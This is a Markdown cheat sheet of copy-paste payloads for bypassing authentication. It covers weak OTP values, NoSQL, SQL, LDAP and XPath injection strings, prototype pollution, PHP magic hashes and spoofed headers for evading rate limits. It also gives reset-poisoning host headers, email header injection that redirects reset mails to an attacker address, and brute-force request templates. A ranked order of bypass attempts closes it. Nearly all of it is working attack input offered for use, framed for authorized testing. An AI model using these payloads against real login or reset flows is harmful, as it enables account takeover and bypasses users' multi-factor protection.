# Payloads & Cheatsheet

Copy-paste library for authentication testing. Replace `‹…›` placeholders, use your own
A/B test accounts, and keep bursts small on production. Much of the structural/OTP/header
material is distilled from the owner's OTP-Bypass Master Checklist §19. Legend: `‹…›`
placeholder · `⚑` gotcha · `★` high-signal.

---

## 1. OTP / verification-code values

```text
000000   0000      111111   1111
123456   1234      4321     999999   9999   12345678
password otp       test
null     undefined nil      NaN      true   false
0        -1        1.23456e5 0x1E240  123456.0   123,456   123_456
 123456  123456    123 456  012345   00123456           ← leading/trailing space, padding
```
⚑ Also try the victim's own data as a weak code: last 4/6 of phone, birth year, `2026`,
`1126` (month-year), padded user-id (`000123`). *(owner's checklist §13.10–13.23)*

## 2. Structural / type / NoSQL payloads (OTP, password, token fields)

```text
# remove / empty / null
otp=                      {"otp":""}        {"otp":null}       {"otp":" "}
{"password":null}         (omit the field entirely)

# type juggling
{"otp":true}   {"otp":0}  {"otp":[]}  {"otp":{}}  {"otp":123456}   (int vs string)
{"password":[]}           password[]=x          user[]=a&user[]=b

# array (validator iterates, accepts any match)
otp[]=1234                otp[]=1234&otp[]=1111
{"otp":["1234","1111","1337","2222"]}

# HTTP parameter pollution / duplicate keys
otp=000000&otp=123456     ?otp=123456&otp=      ?otp=123456&code=000000
{"otp":"000000","otp":"123456"}

# NoSQL operator injection (login + OTP)
{"user":{"$ne":null},"pass":{"$ne":null}}
{"user":{"$gt":""},"pass":{"$gt":""}}
{"user":"admin","pass":{"$regex":"^a"}}        ← pin user, brute pass char-by-char
{"otp":{"$ne":null}}  {"otp":{"$gt":""}}  {"otp":{"$regex":".*"}}  {"otp":{"$in":["000000","123456"]}}
user[$ne]=x&pass[$ne]=x                         ← form-encoded

# prototype pollution
__proto__[otp]=123456     constructor[prototype][verified]=true
```

## 3. Bypass / flag parameters (inject into verify/login/signup bodies)

```text
verified=true     otp_verified=1     skip_otp=true     mfa=false
step=complete     is_verified=true   bypass=1          debug=true     admin=true
role=admin        isAdmin=true       email_verified=true   plan=enterprise
```

## 4. OTP / token parameter-name variants (for fuzzing the field name)

```text
otp  code  token  pin  passcode  verification_code  verificationCode  otp_code
auth_code  sms_code  email_code  security_code  confirm_code  2fa  mfa_code  totp
```

## 5. PHP type-juggling "magic hashes" (login where `md5/sha1 == stored`)

```text
# string whose md5 is a 0e-hash (==-collides with any other 0e magic hash)
md5("240610708")   = 0e462097431906509019562988736854
md5("QNKCDZO")     = 0e830400451993494058024219903391
md5("aabg7XSs")    = 0e087386482136013740957780965295
# string whose sha1 is a 0e-hash
sha1("10932435112")= 0e07766915004133176347055865026311692244
sha1("aaroZmOk")   = 0e66507019969427134894567494305185566735
# usage:  {"password":"240610708"}  when the app does  md5($pw) == $stored_0e_hash
```
⚑ PHP 8: `"abc"==0` is now false, but two numeric-string `0e…` hashes still compare equal,
so hash-vs-hash collisions survive. Fix: `===` + `hash_equals()`.

## 6. SQL / LDAP / XPath auth-bypass one-liners (cross-ref `sqli` skill)

```text
admin'-- -           ' OR '1'='1'-- -          ' OR 1=1 LIMIT 1-- -
" OR ""="            ') OR ('1'='1
LDAP:  *)(uid=*))(|(uid=*          username=*   password=*
XPath: ' or '1'='1
```

## 7. Rate-limit / IP-spoof headers (one per request, rotate the value)

```http
X-Forwarded-For: 127.0.0.1
X-Real-IP: 127.0.0.1
X-Originating-IP: 127.0.0.1
X-Remote-IP: 127.0.0.1
X-Remote-Addr: 127.0.0.1
X-Client-IP: 127.0.0.1
X-Host: 127.0.0.1
X-Forwarded-Host: 127.0.0.1
True-Client-IP: 127.0.0.1
CF-Connecting-IP: 127.0.0.1
Fastly-Client-IP: 127.0.0.1
X-Azure-ClientIP: 127.0.0.1
Forwarded: for=127.0.0.1
Via: 127.0.0.1
X-ProxyUser-Ip: 127.0.0.1
X-HTTP-Method-Override: GET
X-Original-URL: /dashboard
X-Rewrite-URL: /dashboard
```
⚑ Also: multiple values `X-Forwarded-For: 1.2.3.4, 127.0.0.1`, IPv6 `::1`, header casing
(`x-forwarded-for`), duplicate headers, empty value.

## 8. Rate-limit path-normalization variants (same handler, new limit key)

```text
/api/verify      /api/verify/     //api/verify     /api/./verify    /api/verify?
/api/verify%00   /api/verify%20   /api/verify..;/  /api/verify/..;/ /api/verify/../verify
/api//verify     /API/VERIFY      /Api/Verify      /%61pi/verify
```

## 9. Email tricks (reset/verify destination + rate-limit bucket)

```text
# same inbox, different limiter bucket / may bypass uniqueness
victim+1@example.com     victim+tag@example.com
Victim@Example.com       (case)         victim@example.com.     (trailing dot)
victim@example.com%20    victim@example.com%00                  (suffix junk)

# second recipient / header injection in reset "sendTo"
{"email":["victim@example.com","attacker@evil.test"]}
email=victim@example.com&email=attacker@evil.test
victim@example.com%0a%0dcc:attacker@evil.test
victim@example.com,attacker@evil.test
```

## 10. Reset-poisoning host headers (send with `/forgot`)

```http
Host: ‹YOUR-HOST›
# or keep real Host and add one of:
X-Forwarded-Host: ‹YOUR-HOST›
X-Host: ‹YOUR-HOST›
X-Forwarded-Server: ‹YOUR-HOST›
X-Original-Host: ‹YOUR-HOST›
Forwarded: host=‹YOUR-HOST›
# duplicate Host (app reads the 2nd) / absolute-URI request line:
Host: target.com
Host: ‹YOUR-HOST›
```

## 11. Request skeletons

**Login brute (Intruder position):**
```http
POST /login HTTP/1.1
Host: ‹target›
Content-Type: application/x-www-form-urlencoded

username=‹victim›&password=§FUZZ§
```

**OTP verify brute:**
```http
POST /api/verify-otp HTTP/1.1
Host: ‹target›
Content-Type: application/json

{"email":"‹victim›","otp":"§000000§"}
```

**Cross-account OTP (A's code on B):**
```http
POST /api/verify-otp HTTP/1.1
Content-Type: application/json

{"email":"‹victim-B›","otp":"‹code sent to attacker-A›"}
```

**Reset-to-arbitrary-email:**
```http
POST /api/forgot-password HTTP/1.1
Content-Type: application/json

{"email":"‹victim-B›","sendTo":"‹attacker-A›"}
```

**GraphQL batched OTP brute (per-request-limit bypass):**
```graphql
mutation {
  a: verifyOtp(email:"‹victim›", code:"000000"){ success }
  b: verifyOtp(email:"‹victim›", code:"000001"){ success }
  c: verifyOtp(email:"‹victim›", code:"000002"){ success }
}
```

## 12. Grep patterns (for leaks in responses / JS / source maps)

```bash
grep -iE 'otp|code|verif|passcode|pin|token|secret|master|bypass|debug|000000|123456'
# in reset/send responses, app.js, *.js.map, HTML comments, Set-Cookie, headers
```

---

## Quick-win order (do these first)

1. Remove / empty / `null` / `000000` the OTP or password param.
2. Read the send/login response + every header for a leaked code/token.
3. Flip `success`/`verified`/`mfa_required` and the status code (then confirm server-side).
4. Reuse the same OTP/reset-token twice.
5. Use A's OTP/token on B's account (cross-account / IDOR).
6. Force-browse / direct-API past the OTP or login step.
7. 10–20-request burst to test the limiter; then `X-Forwarded-For` rotation.
8. Race 20 parallel verifies (single-packet).
9. Change email/phone in the send **and** verify requests.
10. Check the mobile/legacy/GraphQL API for a missing OTP/2FA/limit.
11. Check MFA disable/reset and email-change for missing re-auth.
12. Try `0e` magic hash and `{"$ne":null}` on the login form.

*(order adapted from the owner's checklist §17)*
